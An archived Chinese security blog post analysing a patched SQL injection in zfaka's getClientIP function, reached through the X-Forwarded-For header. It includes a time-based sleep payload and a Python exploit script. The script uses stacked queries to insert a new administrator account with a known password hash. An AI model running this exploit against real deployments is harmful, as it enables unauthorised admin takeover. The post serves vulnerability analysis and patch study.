---
title: zfaka注入分析
author: Sp4ce
blog_name: Sp4ce's Blog
blog_url: https://0x20h.com/
source_url: https://0x20h.com/p/1129.html
published_at: '2021-07-28'
archived_at: '2026-12-29'
category: 05-code-audit
tags:
- 代码审计
- 日常
summary: zfaka官方于7月11日发布了补丁，修复了一处sql注入，简单记录下分析过程 0x01补丁补丁显示修改了application/function/F_Network.php文件，该文件的getClientIP函数使用了网络上通用遍历XFF等header头获取真实IP的方法,但是获取完XFF后根据,截断获取第一个值后直...
license: 版权归原作者所有
content_hash: sha256:3eb51a9ab1a32bca9e7222a179c563cf64bd8b587cb06ef01665d57f96cb0834
---

> **原文标题**：zfaka注入分析
> **作者 / 博客**：Sp4ce（[Sp4ce's Blog](https://0x20h.com/)）
> **原文链接**：<https://0x20h.com/p/1129.html>
> **发布日期**：2021-07-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

`zfaka`官方于7月11日发布了补丁，修复了一处`sql`注入，简单记录下分析过程

# 0x01补丁

补丁显示修改了`application/function/F_Network.php`文件，该文件的`getClientIP`函数使用了网络上通用遍历`XFF`等`header`头获取真实IP的方法,但是获取完`XFF`后根据`,`截断获取第一个值后直接返回IP

![image-20210728085410832](./images/01.webp)

# 0x02 分析

全局搜索下调用该函数的位置，发现前台的`application/modules/Product/controllers/Order.php`文件和`application/modules/Product/controllers/Query.php`调用了该函数，对应功能为下单和订单查询功能

![image-20210728085907920](./images/02.webp)

进一步确认后为`application/modules/Product/controllers/Query.php`第151行为存在漏洞的代码

# 0x03 动态调试

对151行下断点进行调试

![image-20210728090043966](./images/03.webp)

找到对应功能

![image-20210728091246070](./images/04.webp)

成功断下，单步跟入

![image-20210728091307932](./images/05.webp)

发现在`application/library/Core/Model.php`中的`Where`方法对`orderid` 、`isdelete` 、 `ip` 直接进行了拼接

![image-20210728091614986](./images/06.webp)

并在`select`方法中调用`generateSQL`方法进行拼接生成`sql`语句并执行

![image-20210728091834330](./images/07.webp)

![image-20210728091932567](./images/08.webp)

用`burpsuite`修改`XFF`发包进行测试

![image-20210728093635762](./images/09.webp)

命中断点后获取到的IP为`"or sleep(2)-- x`执行的`sql`语句变为

```sql
SELECT * FROM `t_order` WHERE `orderid` = "xxxxxx" AND `isdelete` = "0" AND `ip` = ""or sleep(2)-- x" AND addtime>=1624844145 ORDER BY `id` desc
```

![image-20210728093649577](./images/10.webp)

![image-20210728093738524](./images/11.webp)

去掉`debug_session`发包测试，延时3秒

![image-20210728093942716](./images/12.webp)

该处还支持堆叠注入，因此可以执行包括不限于添加管理、会员等功能。

半自动化脚本关键代码如下

```python
def insertData(url):
    vul_url='product/query/ajax/'
    try:
        session= requests.Session()
        res=session.get(url,verify=False)
        phpsessionid=res.headers['Set-Cookie']
        searchObj = re.search( r'var TOKEN = ".*";', res.text, re.M|re.I)
        if searchObj:
            CSRF_TOKEN=searchObj.group(0).replace('var TOKEN = "','').replace('";','')
        else:
            print('获取CSRF_TOKEN失败')
            exit
        data['zlkbmethod']='orderid'
        data['csrf_token']=CSRF_TOKEN
        print('浏览器访问{URL}，将[Cookie: {phpsessionid}]替换至浏览器Cookie中,获取验证码并输入至脚本中。'.format(phpsessionid=phpsessionid,URL=url+'product/query/?zlkbmethod=orderid').replace('; path=/',''))
        data['vercode']=input('验证码:')
        headers['X-Forwarded-For']='1111";insert into t_admin_user(`id`)  values (\'{RandomNum}\');UPDATE t_admin_user SET `email`=\'{EMAIL}\' WHERE id = \'{RandomNum}\' ;UPDATE t_admin_user SET `password`=\'76b1807fc1c914f15588520b0833fbc3\' WHERE id = \'{RandomNum}\';UPDATE t_admin_user SET `secret`=\'78e055\' WHERE id = \'{RandomNum}\'#'.format(RandomNum=RNDNUM,EMAIL=EMAIL.lower())
        res=session.post(url+vul_url,data=data,headers=headers,verify=False)
        if res.status_code==200 and '1005' in res.text:
            print('exploit success, account add success\nuse {EMAIL} 123456 to login {URL}'.format(EMAIL=EMAIL.lower(),URL=url+'/admin'))
        else:
            print('exploit failed.')
    except:
        print('Network Error.')
```
